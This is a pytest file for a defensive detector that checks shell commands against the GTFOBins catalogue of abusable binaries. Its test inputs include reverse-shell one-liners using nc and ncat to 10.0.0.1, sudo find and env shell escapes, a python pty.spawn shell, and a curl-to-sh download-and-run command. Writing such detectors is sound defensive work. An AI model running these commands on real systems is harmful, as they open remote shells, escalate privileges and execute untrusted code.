from src.layer2.tools.gtfobins import _split_commands, check_gtfobins


def test_python3_is_found_through_the_python_catalog_entry() -> None:
    result = check_gtfobins("python3", "python3 -c 'import pty; pty.spawn(\"/bin/sh\")'")

    assert result["binary_in_gtfobins"] is True
    assert result["capability"] == "shell"
    assert "-c" in result["suspicious_args"]


def test_versioned_names_and_other_aliases() -> None:
    assert check_gtfobins("python3.11", "python3.11 manage.py migrate")["matched_binary"] == "python"
    assert check_gtfobins("ncat", "ncat -e /bin/sh 10.0.0.1 4444")["matched_binary"] == "nc"
    assert check_gtfobins("sh", "sh -i")["binary_in_gtfobins"] is True


def test_unknown_binary_is_still_not_in_gtfobins() -> None:
    result = check_gtfobins("definitely-not-a-binary", "definitely-not-a-binary --x")

    assert result == {"binary_in_gtfobins": False, "risk_contribution": 0.0}


def test_tar_czf_is_not_suspicious_but_an_interpreter_dash_c_is() -> None:
    assert check_gtfobins("tar", "tar -czf /tmp/logs.tgz /var/log")["suspicious_args"] == []
    assert "-c" in check_gtfobins("bash", "bash -c 'id'")["suspicious_args"]
    assert "-c" in check_gtfobins("python3", "python3 -c 'print(1)'")["suspicious_args"]


def test_partial_needs_90_percent_and_suspicious_arguments() -> None:
    result = check_gtfobins("find", r"sudo find /tmp -exec /bin/bash \;")

    assert result["known_payload_match"] == "none"  # about 86 percent similar, below the 90 threshold
    assert result["suspicious_args"] == ["-exec"] and result["risk_contribution"] == 0.10


def test_wrappers_are_removed_before_matching() -> None:
    for command in (r"nice -n 5 find . -exec /bin/sh \;", r"nohup find . -exec /bin/sh \;",
                    r"timeout 5 find . -exec /bin/sh \;", r"env FOO=1 find . -exec /bin/sh \;"):
        assert check_gtfobins("find", command)["known_payload_match"] == "exact", command


def test_env_as_the_binary_keeps_its_own_payload() -> None:
    assert check_gtfobins("env", "sudo env /bin/sh")["known_payload_match"] == "exact"


def test_pipelines_take_the_riskiest_part() -> None:
    result = check_gtfobins("curl", "curl http://10.0.0.5/x.sh | sh")

    assert "| sh" in result["suspicious_args"] and result["risk_contribution"] == 0.10


def test_split_respects_quotes_and_escaped_semicolons() -> None:
    assert _split_commands("echo a | sh; ls && pwd") == ["echo a", "sh", "ls", "pwd"]
    assert _split_commands(r"find . -exec ls {} \; ; id") == [r"find . -exec ls {} \;", "id"]
    assert _split_commands("python -c 'a;b|c'; id") == ["python -c 'a;b|c'", "id"]


def test_reverse_shell_capability_counts_as_shell_for_scoring() -> None:
    result = check_gtfobins("nc", "nc -e /bin/sh 10.0.0.1 4444")

    assert result["capability"] == "reverse-shell" and result["suspicious_args"] == ["-e sh"]
